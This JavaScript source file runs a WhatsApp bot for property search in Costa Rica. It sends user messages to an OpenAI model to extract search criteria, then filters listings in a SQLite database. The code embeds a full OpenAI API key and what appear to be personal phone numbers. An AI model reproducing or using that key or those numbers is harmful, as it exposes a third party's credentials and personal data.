const { BufferJSON, WA_DEFAULT_EPHEMERAL, generateWAMessageFromContent, proto, generateWAMessageContent, generateWAMessage, prepareWAMessageMedia, areJidsSameUser, getContentType } = require("@adiwajshing/baileys");
const fs = require("fs");
const util = require("util");
const chalk = require("chalk");
const { Configuration, OpenAIApi } = require("openai");
const sqlite3 = require('sqlite3').verbose();
const prefixes = ['Cicero', 'cicero', 'Help', 'help'];
const authorizedNumbers = ['917878129383'];  // Numbers of Aurel Robert


let setting = require("./key.json");
const { unsupportedMediaType } = require("@hapi/boom");
const { property } = require("lodash");

function getCurrentDateAndTimeInGMT6() {
  const date = new Date();
  const options = {
    year: 'numeric', month: '2-digit', day: '2-digit',
    hour: '2-digit', minute: '2-digit', second: '2-digit',
    hour12: false, timeZone: 'Etc/GMT+6'
  };
  return new Intl.DateTimeFormat('de-DE', options).format(date);
}

function getCurrentDate() {
  const date = new Date();
  const options = {
    year: 'numeric', month: '2-digit', day: '2-digit',
    timeZone: 'Etc/GMT+6'
  };
  return new Intl.DateTimeFormat('de-DE', options).format(date).split(',')[0];
}

function getWeekNumber(d) {
  d = new Date(Date.UTC(d.getFullYear(), d.getMonth(), d.getDate()));
  d.setUTCDate(d.getUTCDate() + 4 - (d.getUTCDay() || 7));
  const yearStart = new Date(Date.UTC(d.getUTCFullYear(), 0, 1));
  const weekNo = Math.ceil((((d - yearStart) / 86400000) + 1) / 7);
  return weekNo;
}

// Check if the logging has already been initialized
if (!global.loggingInitialized) {
  global.loggingInitialized = true;

  // Global variables for logging
  let lastLoggedDate = '';
  let logQueue = [];
  let lastLoggedMessage = '';
  let lastLogTime = 0;
  const logDebounceInterval = 500; // Adjust the debounce interval as needed
  const originalConsoleLog = console.log;
  let isWritingLog = false; // Initialize isWritingLog as false

  // Function to format the message with date and time
  function formatMessageWithDateTime(message) {
    return `${getCurrentDateAndTimeInGMT6()} - ${message}`;
  }

  // Function to process the log queue
  function processLogQueue() {
    if (logQueue.length === 0 || isWritingLog) {
      return;
    }

    isWritingLog = true;
    const message = logQueue.shift();

    const weekNumber = getWeekNumber(new Date());
    const logFileName = `./logs_week_${weekNumber}.txt`;
    const logStream = fs.createWriteStream(logFileName, { flags: 'a' });

    logStream.write(message + '\n', () => {
      logStream.end();
      isWritingLog = false;
      processLogQueue(); // Process the next message in the queue
    });
  }

  // Override console.log
  console.log = function (message) {
    // Debounce mechanism to avoid logging duplicates in quick succession
    const now = new Date().getTime();
    if (message === lastLoggedMessage && now - lastLogTime < logDebounceInterval) {
      return; // Skip logging if the same message is repeated too soon
    }
    lastLoggedMessage = message;
    lastLogTime = now;

    const hasDateTime = /\d{2}\.\d{2}\.\d{4}, \d{2}:\d{2}:\d{2}/.test(message);
    let finalMessage = hasDateTime ? message : formatMessageWithDateTime(message);

    // Filter out messages related to reconnection
    const reconnectionMessages = [
      "Connection Lost from Server, reconnecting...",
      "using WA v",
      "Bot successfully connected to server",
      "Type /menu to see menu"
    ];

    // Check if the message contains any of the reconnection messages
    if (reconnectionMessages.some(reconnMsg => message.includes(reconnMsg))) {
      return; // Skip adding these messages to the log
    }

    // Check for a new day to add separator
    const formattedDate = getCurrentDate();
    if (lastLoggedDate !== formattedDate) {
      if (lastLoggedDate !== '') {
        finalMessage = "\n\n\nNEXT DAY - NEXT DAY - NEXT DAY - NEXT DAY - NEXT DAY - NEXT DAY\n\n" + finalMessage;
      }
      lastLoggedDate = formattedDate;
    }

    // Add three line breaks before every line that includes '[ LOGS ]'
    if (message.includes('[ LOGS ]')) {
      finalMessage = "\n\n\n------------\n\n\n\n" + finalMessage; // Three line breaks added here
    }
    originalConsoleLog.call(console, finalMessage); // Original console log

    logQueue.push(finalMessage); // Add to log queue
    processLogQueue(); // Process the log queue
  };

  function logError(error) {
    let errorMessage = (typeof error === 'object' && error !== null) ? JSON.stringify(error, null, 2) : error;
    console.log("[ERROR] " + errorMessage);
  }
}

// Outside your sansekai function, initialize an object to track user results
let results = [];
let userResultsData = {};

// Define counters and flags
let watchFileCounter = 0;
let unwatchFileCounter = 0;
let isWatching = false; // flag to indicate whether the file is currently being watched

// Store references to original methods
const originalWatchFile = fs.watchFile;
const originalUnwatchFile = fs.unwatchFile;

// Replace fs.watchFile with a wrapper
fs.watchFile = function (...args) {
  if (!isWatching) { // Only watch if not already watching
    isWatching = true;
    watchFileCounter++;  // Increment counter
    console.log(`watchFile has been called ${watchFileCounter} times`);
    return originalWatchFile.apply(fs, args);  // Call original method
  }
};

// Replace fs.unwatchFile with a wrapper
fs.unwatchFile = function (...args) {
  if (isWatching) { // Only unwatch if currently watching
    isWatching = false;
    unwatchFileCounter++;  // Increment counter
    console.log(`unwatchFile has been called ${unwatchFileCounter} times`);
    return originalUnwatchFile.apply(fs, args);  // Call original method
  }
};

// Your existing code with the fs.watchFile usage
let file = require.resolve(__filename);
fs.watchFile(file, () => {
  fs.unwatchFile(file);
  console.log(chalk.redBright(`Update ${__filename}`));
  delete require.cache[file];
  require(file);
});


module.exports = sansekai = async (client, m, chatUpdate, store) => {
  try {
    // Get sender's phone number
    const senderNumber = m.sender.replace("@s.whatsapp.net", "");

    // Define body without assigning a value
    var body;

    if (m.mtype === "conversation") {
      body = m.message.conversation;
    } else if (m.mtype == "imageMessage") {
      body = m.message.imageMessage.caption;
    } else if (m.mtype == "videoMessage") {
      body = m.message.videoMessage.caption;
    } else if (m.mtype == "extendedTextMessage") {
      body = m.message.extendedTextMessage.text;
    } else if (m.mtype == "buttonsResponseMessage") {
      body = m.message.buttonsResponseMessage.selectedButtonId;
    } else if (m.mtype == "listResponseMessage") {
      body = m.message.listResponseMessage.singleSelectReply.selectedRowId;
    } else if (m.mtype == "templateButtonReplyMessage") {
      body = m.message.templateButtonReplyMessage.selectedId;
    } else if (m.mtype === "messageContextInfo") {
      body = m.message.buttonsResponseMessage?.selectedButtonId || m.message.listResponseMessage?.singleSelectReply.selectedRowId || m.text;
    }

    // Check if sender's phone number is authorized
    if (!authorizedNumbers.includes(senderNumber)) {
      /*m.reply(`*Thank you for you interest in Cicero (beta version) - Fast, simple, and clear property search in Costa Rica.* 

Access to Cicero is limited to our subscribers. 
We'll contact you very shortly! 

_Cicero is a product from Emperia Technologies S.R.L., based in Potrero, Guanacaste._`);*/
      console.log(`\n\nIgnored message from unauthorized number: ${senderNumber}`);
      return;
    }

    //  Process a message received via WhatsApp 
    var budy = typeof m.text == "string" ? m.text : "";
    // var prefix = /^[\\/!#.]/gi.test(body) ? body.match(/^[\\/!#.]/gi) : "/"
    // var prefix = /^[\\/!#.]/gi.test(body) ? body.match(/^[\\/!#.]/gi) : "/";
    // Split body into words
    var words = body.trim().split(/\s+/); // Splits by one or more spaces
    var firstWord = words[0].toLowerCase(); // Converts the first word to lower case for case-insensitive comparison
    const isCmd2 = body && prefixes.some(prefix => body.startsWith(prefix));
    if (isCmd2) {
      if (firstWord.endsWith(",") || firstWord.endsWith(":") || firstWord.endsWith(";") || firstWord.endsWith("-") || firstWord.endsWith(":")) {
        firstWord = firstWord.slice(0, -1);
      }
    }
    // Set prefix based on the first word
    if (["cicero", "help"].includes(firstWord)) {
      var prefix = firstWord; // Assign the original case of the first word
    } else {
      var prefix = ""; // Leave prefix empty
    }
    let command = prefix;
    const args = body.trim().split(/ +/);
    const pushname = m.pushName || "No Name";
    try {
      botNumber = await client.decodeJid(client.user.id);
    } catch (error) {
      console.error("Error retrieving bot number:", error);
      // Handle the error appropriately, maybe set botNumber to a default or handle the flow differently
    }
    const itsMe = m.sender == botNumber ? true : false;
    let text = args.join(" ");
    const arg = budy.trim().substring(budy.indexOf(" ") + 1);
    const arg1 = arg.trim().substring(arg.indexOf(" ") + 1);
    const from = m.chat;
    const reply = m.reply;
    const sender = m.sender;
    const mek = chatUpdate.messages[0];

    const color = (text, color) => {
      return !color ? chalk.green(text) : chalk.keyword(color)(text);
    };

    // Group
    let groupMetadata = "";
    if (m.isGroup) {
      try {
        groupMetadata = await client.groupMetadata(m.chat);
      } catch (error) {
        console.error("Error retrieving group metadata:", error);
        // Handle the error appropriately here
        // For example, you might choose to set groupMetadata to a default value or handle the flow differently
      }
    }

    const groupName = m.isGroup ? groupMetadata.subject : "";

    let argsLog = budy.length > 30 ? `${budy.substring(0, 30)}...` : budy;

    if (isCmd2 && !m.isGroup) {
      console.log("[ LOGS ]" + " From: " + pushname + ` [ ${m.sender.replace("@s.whatsapp.net", "")} ]`);
    } else if (isCmd2 && m.isGroup) {
      console.log("[ LOGS ]" + " From: ", pushname + ` [ ${m.sender.replace("@s.whatsapp.net", "")} ]` + " IN ", groupName);
    }

    // Check if the message starts with one of the prefixes
    if ((!body || !prefixes.some(prefix => body.startsWith(prefix))) && senderNumber !== "50661787160") {
      // If the message doesn't start with a prefix, 
      try {
        //if (!text) return reply(`Search for properties by simply asking for what you're looking for! Example:\n${prefix}${command} A house with 3 bedrooms in Potrero, ocean view, 600-900k`);

        const openai2 = new OpenAIApi(new Configuration({ apiKey: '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' })); // Second OpenAI instance

        // Send the user's request to the 2nd OpenAI instance
        const systemPrompt = `Firstly, if the user message does not appear to be a property search query or is clearly not intended for property searching,
        respond with 'No search query'. Otherwise, please extract the locations, type, price, number of bedrooms, number of bathrooms, or key features from
        the following text and provide a response formatted as follows: 
        'LocationA: (text containing one town, neighborhood, condominium building, or gated community; add LocationB and so on for other locations), 
        TypeA: (text containing one property type; add TypeB and so one for other types), 
        Price: (integer number, with numerical expression classifier), 
        Feature1: (text containing one key feature of the house, add Feature2 and so on for other features),
        Bedrooms: (float number, with numerical expression classifier), 
        Bathrooms: (float number, with numerical expression classifier)'. 
        Note that the criteria may appear in random order in the attached text. 
        For the Location, there may be multiple locations in the request, in which case assign each of them to a separate field in your response. 
        Still for the Location, note that in indications such as 'close to LocationA', or 'near LocationA', or 'LocationA and surroundings', only the location must appear in your response. 
        Still for the Location, note that the following terms should be interpreted as locations: Hacienda Pinilla, Catalina Cove, Senderos, Altos de Flamingo, Reserva Conchal, Las Ventanas, Tamarindo Park. 
        For the Type, it can be either a House or a Condo; note that the following words must always be replaced by the word 'House': 'Home', 'Villa', 'Townhouse', 'Ranch', 'Single family home'; 
        and the following words must always be replaced by the word 'Condo': 'Condominium', 'Apartment', 'Flat, 'Penthouse'. 
        Still for the Type, there may be multiple types in the request, in which case assign each of them to a separate field in your response; if there is no type indicated leave that element of your response empty. 
        For the Price, if the price (do not confuse with min/max/range related to the bedrooms or bathrooms) is expressed as a range respond with 'range ' followed by the figures separated by a hyphen, 
        if the price (do not confuse with min/max/range related to the bedrooms or bathrooms) is expressed as a minimum respond with 'minimum ' followed by the figure, 
        if the price (do not confuse with min/max/range related to the bedrooms or bathrooms) is expressed as a maximum (or if the price is just a single figure without further indication) respond with 'maximum ' followed by the figure. 
        Still for the Price, note that the letter 'k' or 'K' after a figure means this figure should be multiplied by 1000; and the letter 'm' or 'M' after a figure means this figure should be multiplied by 1000000. 
        Still for the Price, note that Bedrooms and Bathrooms can also have a minimum, maximum, or range indication, but min/max/range indications related to the Bedrooms or Bathrooms do not apply to the Price therefore make sure to separate indications related to the Price and indications related to the Bedrooms or Bathrooms and do not take into account any Bedrooms or Bathrooms min/max/range indication in your response about the price. 
        For Features, note that the key features are generally (but not limited to) elements such as: 'Luxury', 'Ocean view', 'Gated community', 'Pool' (if text contains 'Swimming pool' reply 'Pool'), 'Close to the beach', 'Close to schools', 'Beachfront', 'Walking distance to beach', or another specific feature used to described the style, situation, or aspect of the house, but the number of bedrooms or bathrooms or the size of the house must not be considered as special features; 
        note that there may be multiple features in the request, in which case assign each of them to a separate field in your response. 
        Still for the Features, note that a mention such as 'close to LocationA' (for example, 'close to Tamarindo') is not a feature, it is an indication of location. 
        For the Bedrooms, note that the following words must be considered equivalent to 'Bedrooms': 'Beds', 'Br', 'beds', 'br'. 
        Still for Bedrooms, if it's a range (do not confuse with min/max/range related to the price or bathrooms) respond with 'range ' followed by the figures separated by a hyphen, if it's a minimum (do not confuse with min/max/range related to the price or bathrooms) respond with 'minimum ' followed by the figure, 
        if it's a maximum (do not confuse with min/max/range related to the price or bathrooms) respond with 'maximum ' followed by the figure (do not interpret a big number as a maximum if there is no clear indication that it should be considered a maximum), 
        if it's a single figure respond 'exact ' followed by the figure (even if it's a high number with multiple digits, as long as it's just one number). 
        For the Bathrooms, note that the following words must be considered equivalent to 'Bathrooms': 'Baths', 'baths'. 
        Still for Bathrooms, if it's a range respond with 'range ' followed by the figures (separated by a hyphen), if it's a minimum respond with 'minimum ' followed by the figures, 
        if it's a maximum respond with 'maximum ' followed by the figure, if it's a single figure respond 'exact ' followed by the figure. 
        If one of the criteria can't be found in the user prompt, leave one blank space in your response (don't mention 'empty', nor 'undefined', nor 'N/A', leave it blank like this '') but maintain the response format as indicated. 
        Don't include any introduction or explanation.`;
        let response2;
        try {
          response2 = await openai2.createChatCompletion({
            model: "gpt-4-1106-preview",
            messages: [
              {
                role: "system",
                content: systemPrompt,
              },
              { role: "user", content: text },
            ],
          });
          // Use response2.data.choices[0].message.content for further operations
        } catch (error) {
          console.error("Error retrieving chat completion: ", error);
          // Handle the error appropriately here
          // You might set a fallback message or handle the error differently depending on your needs
        }

        let AIResponse = response2.data.choices[0].message.content;

        // Check if the AI response is "No search query"
        if (AIResponse.trim() === "No search query") {
          console.log("Received 'No search query' from AI, exiting without replying.");
          return; // Exit the function early without replying to the user
        }

        // Extract the property details from the response
        let propertyDetails = extractDataFromMessage(AIResponse);

        // Check the number of criteria extracted
        let criteriaCount = Object.values(propertyDetails).filter(value => value && value.trim() !== '' && value.trim().toLowerCase() !== 'undefined' && value.trim().toLowerCase() !== 'n/a').length;

        // Print the criteria that have been counted
        console.log("Search criteria : " + Object.values(propertyDetails));

        // If less than 2 criteria were extracted, ask for additional detail and exit the function
        if (criteriaCount < 1) {
          m.reply(`Our apologies, but the details provided were not sufficient to perform a search. Please provide at least 2 criteria among the following: type of property, location, price, number of bedrooms, number of bathrooms, or special features.

To see the userguide, type 'Help'.
To request support, simply start your message with 'Cicero' and explain the situation. We will reply asap.`);
          console.log("No results - Insufficient search criteria");
          return;
        }

        // Query the SQLite database
        const db = new sqlite3.Database('master_db_merged.db', sqlite3.OPEN_READONLY, (err) => {
          if (err) {
            logError(err.message);
            return;
          }
        });

        async function handleIncomingMessage(client, message, options) {
          console.log("---------------------------------------------------------------Inside the function");
          // Check if the received message is related to city confirmation
          if (message === '/confirmcity') {
            console.log("---------------------------------------------------------------Inside the if");
            // Send a message asking for city confirmation with options
            const confirmationMessage = `There are multiple towns of that name in different district, and provinces in the country \n\nPlease confirm your city:`;

            // Combine confirmation message and options
            const fullMessage = `${confirmationMessage}\n${options.map((option, index) => `${index + 1}. ${option}`).join('\n')}`;
            return m.reply(fullMessage);
            // Send the message with options
            // await client.sendText(message.chat, fullMessage);
          }
        }

        async function searchNearestTowns(locationsArray) {
          console.log("Function start");
          const sqlite3 = require('sqlite3').verbose();
          const dbPath = 'master_db_merged.db';

          return new Promise((resolveOuter, rejectOuter) => {
            const db = new sqlite3.Database(dbPath, sqlite3.OPEN_READONLY, (err) => {
              if (err) {
                console.error("Error opening database:", err.message);
                rejectOuter(err);
                return;
              }
            });

            let loc1Details = {};
            let loc2Details = [];
            let processedLocations = [];

            console.log(`Locations array: ${locationsArray}`);

            const processLocation = async (location) => {
              console.log(`Processing location: ${location}`);
              return new Promise(async (resolve, reject) => {
                const sql = `SELECT * FROM Locations WHERE Location_name = ? OR Aliases IS NOT NULL`;
                db.all(sql, [location], async (err, rows) => {
                  if (err) {
                    console.log(`Error ${err}`);
                    reject(err);
                    return;
                  }

                  const matchingRows = rows.filter(row =>
                    row.Location_name.toLowerCase() === location.toLowerCase() ||
                    (row.Aliases && row.Aliases.split(' - ').map(alias => alias.toLowerCase()).includes(location.toLowerCase()))
                  );

                  if (matchingRows.length === 0) {
                    console.log(`No matching rows found for ${location}`);
                    resolve();
                    return;
                  }

                  if (matchingRows.length > 1) {
                    // Multiple matches found, ask the user for confirmation
                    console.log(`Multiple matches found for ${location}. Please choose one:`);
                    let formattedRows = [];
                    matchingRows.forEach((row, index) => {
                      formattedRows.push(`${row.Location_name} ${row.District} ${row.Province}`);
                    });
                    await handleIncomingMessage(client, '/confirmcity', formattedRows);
                    // You can implement a mechanism to get the user's choice, for example, through user input.
                    // For simplicity, let's assume the user selects the first option.
                    const userChoice = 3;
                    const chosenRow = matchingRows[userChoice - 1];

                    console.log(`User selected: ${chosenRow.Location_name}`);
                    await handleLocation(chosenRow);

                  } else {
                    // Only one match found
                    const matchedRow = matchingRows[0];
                    await handleLocation(matchedRow);
                  }

                  resolve();
                });
              });
            };

            const handleLocation = async (matchedRow) => {
              if (["condominium", "gated community", "residential community", "neighborhood", "beach", "resort"].includes(matchedRow.Location_type.toLowerCase())) {
                const detailSql = `SELECT Location_name FROM Locations WHERE Location_ID = ?`;

                const row = await new Promise((innerResolve, innerReject) => {
                  db.get(detailSql, [matchedRow.Town_loc1], (detailErr, detailRow) => {
                    if (detailErr) {
                      console.error(`Error fetching town_loc1_name: ${detailErr}`);
                      innerReject(detailErr);
                    } else {
                      innerResolve(detailRow);
                    }
                  });
                });

                if (row) {
                  loc1Details[matchedRow.Location_name] = {
                    townLoc1: matchedRow.Town_loc1,
                    townLoc1Name: row.Location_name,
                    aliases: matchedRow.Aliases ? matchedRow.Aliases.split(' - ') : []
                  };
                } else {
                  loc1Details[matchedRow.Location_name] = {
                    townLoc1: matchedRow.Town_loc1,
                    aliases: matchedRow.Aliases ? matchedRow.Aliases.split(' - ') : []
                  };
                }
                console.log(`Location ${matchedRow.Location_name} is a loc1 type with Town_loc1: ${matchedRow.Town_loc1}`);
              } else {
                loc2Details.push(matchedRow.Location_name);
                console.log(`Location ${matchedRow.Location_name} is a loc2 type or does not match any aliases exactly.`);
              }
            };

            Promise.all(locationsArray.map(location => processLocation(location))).then(() => {
              // Filter out loc2 locations that are related to loc1 locations
              let finalLocations = Object.keys(loc1Details).concat(loc2Details.filter(loc2 => !Object.values(loc1Details).some(loc1 => loc1.townLoc1Name === loc2 || loc1.aliases.includes(loc2))));
              console.log(`Loc1details ${JSON.stringify(loc1Details, null, 2)}`)
              console.log(`Loc2details ${loc2Details}`)
              //console.log(`Loc1 aliases ${loc1.aliases}`)
              //console.log(`Loc2 ${loc2}`)
              console.log(`Final locations ${finalLocations}`);
              const findNearestTowns = async (location, isLoc1) => {
                return new Promise((resolve, reject) => {
                  let radius = isLoc1 ? 1 : 5; // 1km for loc1, 5km for loc2
                  // Adjusted SQL query to remove Location_ID check and ensure Aliases column is checked for non-empty values
                  const sql = `SELECT * FROM Locations WHERE Location_name = ? OR Aliases != ''`;
                  console.log(`Location ${location}, loc 1 details ${JSON.stringify(loc1Details[location], null, 2)}`);
                  db.all(sql, [location], (err, rows) => {
                    if (err) {
                      console.log(`Error: ${err}`);
                      reject(err);
                      return;
                    }
                    if (!rows) {
                      console.log(`No data found for location: ${location}`);
                      resolve();
                      return;
                    }
                    console.log("Before matched row")
                    // Updated logic to process based on Location_name and Aliases
                    const matchedRow = rows.find(row => row.Location_name === location || row.Aliases.split(' - ').includes(location));
                    console.log(`Final location: ${location}`)
                    console.log(`Final matched row: ${JSON.stringify(matchedRow, null, 2).slice(0, 100)}`)
                    if (matchedRow) {
                      const nearestTowns = Object.keys(matchedRow).filter(key => key.startsWith('Nearest_Town_')).map(key => matchedRow[key]).filter(townInfo => {
                        const parts = townInfo.split(' - ');
                        const distance = parseFloat(parts[parts.length - 1]);
                        return !isNaN(distance) && distance <= radius;
                      }).map(townInfo => {
                        const parts = townInfo.split(' - ');
                        return { name: parts[1], distance: parseFloat(parts[parts.length - 1]) };
                      });
                      // console.log(`Nearest towns for ${location}: ${JSON.stringify(nearestTowns, null, 2)}`);
                      processedLocations.push({ location, nearestTowns });
                    } else {
                      console.log(`No matching location found for the specified conditions: ${location}`);
                    }
                    resolve();
                  });
                });
              };

              Promise.all(finalLocations.map(location => findNearestTowns(location, Object.keys(loc1Details).includes(location)))).then(() => {
                db.close();
                // console.log(`Processed locations: ${JSON.stringify(processedLocations, null, 2)}`);
                resolveOuter(processedLocations);
              }).catch(error => {
                console.error(`Error finding nearest towns: ${error}`);
                rejectOuter(error);
              });
            }).catch(error => {
              console.error(`Error processing locations: ${error}`);
              rejectOuter(error);
            });
          });
        }

        // Convert the property details into an SQL query
        let sqlQuery = await convertExtractedDataToSQL(propertyDetails, db);

        // Define a function to get the total number of entries
        function getTotalEntries(callback) {
          const countQuery = "SELECT COUNT(*) AS total FROM properties";
          db.get(countQuery, [], (countErr, countRow) => {
            if (countErr) {
              callback(countErr, null); // Pass the error to the callback
            } else {
              callback(null, countRow.total); // Pass the total count to the callback
            }
          });
        }

        // Use the getTotalEntries function
        getTotalEntries((err, totalEntries) => {
          if (err) {
            throw err; // Handle the error appropriately
          }

          console.log(`Total number of entries in the properties database: ${totalEntries}`);


          db.all(sqlQuery, [], (err, initialRows) => {
            if (err) {
              console.error("Error running sql query:", err.message);
              //return;  // Exit the function or handle the error as needed
            }
            console.log("345 - Db query");

            let combinedRows = initialRows.slice();
            let searchValues = [];

            processCombinedData();

            async function processCombinedData() {
              console.log("397 - Start processcombineddata");
              let combinedFilteredRows = combinedRows; // Initialize with the original dataset
              /*if(propertyDetails.LocationA === "Guanacaste"){
                  propertyDetails.LocationA = "";
              }*/
              // Assuming propertyDetails is an object with keys like LocationA, LocationB, etc.
              let allLocations = [];
              for (const [key, value] of Object.entries(propertyDetails)) {
                if (key.startsWith('Location') && value) {
                  allLocations.push(value.toLowerCase());
                }
              }

              // Ensure allLocations is not empty before proceeding
              if (allLocations.length === 0) {
                console.log("No locations to process.");
                return;
              }
              console.log(`All locations ${allLocations}`);
              console.log("Before function call");
              // Call searchNearestTowns with all locations at once
              try {
                const locationsResults = await searchNearestTowns(allLocations);
                // console.log(`Raw Location results: ${JSON.stringify(locationsResults, null, 2)}`);

                console.log("After function call else");
                // Process results
                if (!Array.isArray(locationsResults) || !locationsResults.every(result => result.hasOwnProperty('location') && Array.isArray(result.nearestTowns))) {
                  console.error("Invalid format for locationsResults", locationsResults);
                  return;
                }
                locationsResults.forEach(result => {
                  const { location, nearestTowns } = result;
                  // console.log(`Location ${location} nearest town ${JSON.stringify(nearestTowns, null, 2)}`)
                  // Add the original location
                  console.log(`Search values before ${searchValues}`)
                  searchValues.push(location);
                  console.log(`Search values after location ${searchValues}`)
                  // Add nearest towns, ensuring not to duplicate the original location
                  nearestTowns.forEach(town => {
                    const townNameLower = town.name.toLowerCase();
                    if (!searchValues.includes(townNameLower) && townNameLower !== location.toLowerCase()) {
                      searchValues.push(townNameLower);
                    }
                  });
                  console.log(`Search values after nt ${searchValues}`)

                });
              } catch (error) {
                console.error("Error retrieving nearest towns:", error);
              }

              console.log("404 - Collect all location values");

              console.log(`propertyA ${propertyDetails.LocationA}`)
              console.log(`Combined filtered rows ${JSON.stringify(combinedFilteredRows, null, 2).slice(0, 500)}`)

              // Check if LocationA is "Guanacaste", apply Location5 filter and then exit to processFilteredData
              if (propertyDetails.LocationA && propertyDetails.LocationA.toLowerCase() === "guanacaste") {
                combinedFilteredRows = combinedFilteredRows.filter(row => row.Location5 && row.Location5.toLowerCase() === "guanacaste");
                console.log("Special filtering for Guanacaste applied, moving to processFilteredData");
                processFilteredData(); // Call processFilteredData directly after applying the filter
                return; // Exit the function
              }

              console.log(`Search values ${searchValues}`)
              // Skip location filtering if no location criteria are provided
              //let combinedFilteredRows = combinedRows; // Initialize with the original dataset
              if (searchValues) {
                console.log("413 - Start filtering location");
                if (propertyDetails.LocationA != "Guanacaste") {
                  // Define filtering function for Location2_and_aliases
                  const filterByLocation2AndAliases = (row) => {
                    if (!row.Location2_and_aliases) return false;
                    // Splitting 'Location2_and_aliases' by ' - ' to get individual aliases as separate strings
                    const locations = row.Location2_and_aliases.split(' - ').map(s => s.trim().toLowerCase());
                    console.log("420 - End filter loc2andal");
                    // Using === for strict equality comparison to ensure exact match
                    return searchValues.some(searchValue => locations.some(location => location === searchValue.toLowerCase()));
                  };


                  // Apply filter for Location2_and_aliases
                  const filteredRowsLocation2AndAliases = combinedRows.filter(filterByLocation2AndAliases);
                  //console.log(`filtered rows loc2andal ${JSON.stringify(filteredRowsLocation2AndAliases, null, 2)}`)
                  const nonMatchingRowsLocation2AndAliases = combinedRows.filter(row => !filterByLocation2AndAliases(row));

                  // Define filtering function for Location2
                  const filterByLocation2 = (row) => {
                    if (!row.Location2) return false;
                    console.log("430 - End filter loc2");
                    return searchValues.some(searchValue => row.Location2.toLowerCase() === searchValue.toLowerCase());
                  };

                  const filteredRowsLocation2 = nonMatchingRowsLocation2AndAliases.filter(filterByLocation2);
                  const nonMatchingRowsLocation2 = nonMatchingRowsLocation2AndAliases.filter(row => !filterByLocation2(row));

                  // Define filtering function for Location1
                  const filterByLocation1 = (row) => {
                    if (!row.Location1) return false;
                    // console.log("438 - End filter loc1");
                    // console.log(`Row loc1 ${row.Location1.toLowerCase()}`)
                    return searchValues.some(searchValue => row.Location1.toLowerCase() === searchValue.toLowerCase());
                  };

                  // console.log(`Rows left ${JSON.stringify(nonMatchingRowsLocation2, null, 2)}`)
                  const filteredRowsLocation1 = nonMatchingRowsLocation2.filter(filterByLocation1);
                  // Combine the results from different filters only if there are location criteria
                  combinedFilteredRows = filteredRowsLocation2AndAliases.concat(filteredRowsLocation2, filteredRowsLocation1);
                  console.log("446 - End filtering");
                }
                // Process the initial rows to find unique duplicate numbers
                let duplicateNumbers = new Set();
                combinedFilteredRows.forEach(row => {
                  if (row.Duplicate) {
                    duplicateNumbers.add(row.Duplicate);
                  }
                });
                console.log("358 - Find unique dup numbers");

                const fetchAndCombineRows = (duplicateNumber, callback) => {
                  let query = `SELECT * FROM properties WHERE Duplicate = ? AND ID NOT IN (${combinedFilteredRows.map(r => r.ID).join(", ")})`;
                  db.all(query, [duplicateNumber], (err, newRows) => {
                    if (err) {
                      callback(err);
                      return;
                    }
                    combinedFilteredRows = combinedFilteredRows.concat(newRows);
                    callback(null); // callback without error
                  });
                };

                // Start fetching and combining rows for each duplicate number
                let tasksCompleted = 0;
                console.log("376 - Start dup rows extraction");
                if (duplicateNumbers.size === 0) {
                  processFilteredData(); // Directly process data if there are no duplicates to fetch
                } else {
                  duplicateNumbers.forEach(duplicateNumber => {
                    fetchAndCombineRows(duplicateNumber, (err) => {
                      if (err) {
                        // Handle error
                        console.error("Error fetching additional rows:", err);
                        return;
                      }

                      tasksCompleted++;
                      if (tasksCompleted === duplicateNumbers.size) {
                        console.log("Task completed");
                        console.log("Dup number size " + duplicateNumbers.size)
                        processFilteredData(); // Process data when all fetching is completed
                      }
                    });
                  });
                  console.log("395 - End dup rows extraction");
                }
              } else {
                processFilteredData();
              }

              function processFilteredData() {
                // Group rows by 'Duplicate' number, treating non-duplicates as individual groups; each group is assigned a most recent date that will serve to sort them
                let groups = {};
                console.log("452 - Group duplicates");
                combinedFilteredRows.forEach(row => {
                  const key = row.Duplicate ? row.Duplicate : `unique_${row.ID}`;
                  if (!groups[key]) {
                    groups[key] = {
                      rows: [],
                      mostRecentDate: new Date('1900-01-01') // Initialize with an old date
                    };
                  }
                  groups[key].rows.push(row);
                  const rowDate = new Date(row.Last_modified_date);
                  if (rowDate > groups[key].mostRecentDate) {
                    groups[key].mostRecentDate = rowDate;
                  }
                });

                // Filter out groups older than 2 years and sort groups by most recent date
                console.log("470 - Filter old groups");
                const currentDate = new Date();
                const twoYearsAgo = new Date(currentDate.setFullYear(currentDate.getFullYear() - 2));
                const sortedGroups = Object.values(groups)
                  .filter(group => group.mostRecentDate > twoYearsAgo)
                  .sort((a, b) => b.mostRecentDate - a.mostRecentDate);

                // Iterate over each group to sort its rows and assign a rank based on recency
                sortedGroups.forEach((group, index) => {
                  // Sort the 'rows' array of each group by 'Last_modified_date' in descending order
                  group.rows.sort((a, b) => {
                    // Convert dates to Date objects for comparison
                    let dateA = new Date(a.Last_modified_date);
                    let dateB = new Date(b.Last_modified_date);
                    return dateB - dateA; // Descending order
                  });

                  // Assigning rank based on the position in the sorted array (1-indexed)
                  group.rank = index + 1;
                });

                // Prepare the result string with a limit of 20 entries
                let results = `Here are the most recent listings I found, out of ${totalEntries} listings from 35 websites in GU & PA:\n`;

                // Start with empty arrays to collect feature and location descriptions
                let typesList = [];
                let locationsList = [];
                let featuresList = [];

                // Loop through each key in propertyDetails to collect types, features, and locations
                console.log("499 - Collect features types locs");
                for (let key in propertyDetails) {
                  // Collect locations
                  if (key.match(/^Location[A-Z]$/)) {
                    locationsList.push(propertyDetails[key]);
                  }
                  // Collect types
                  if (key.match(/^Type[A-Z]$/)) {
                    typesList.push(propertyDetails[key]);
                  }
                  // Collect features
                  if (key.startsWith("Feature")) {
                    featuresList.push(propertyDetails[key]);
                  }
                }

                // Join all collected features and locations into single strings, separated by commas
                let typesDisplay = typesList.join(", ");
                let locationsDisplay = locationsList.join(", ");
                let featuresDisplay = featuresList.join(", ");

                function cleanCriteria(value) {
                  // Check if the value is the string "undefined" and replace it with an empty string
                  return (value === "undefined" || value === undefined) ? "" : value;
                }

                // Sanitize each criteria
                let cleanType = cleanCriteria(typesDisplay);
                let cleanLocations = cleanCriteria(locationsDisplay);
                let cleanPrice = cleanCriteria(propertyDetails.Price);
                let cleanFeatures = cleanCriteria(featuresDisplay);
                let cleanBedrooms = cleanCriteria(propertyDetails.Bedrooms);
                let cleanBathrooms = cleanCriteria(propertyDetails.Bathrooms);

                // Search criteria recap
                results += `_(Type: ${cleanType} - Locations: ${cleanLocations} - Price: ${cleanPrice} - Special features: ${cleanFeatures} - Bedrooms: ${cleanBedrooms} - Bathrooms: ${cleanBathrooms})_\n\n`;
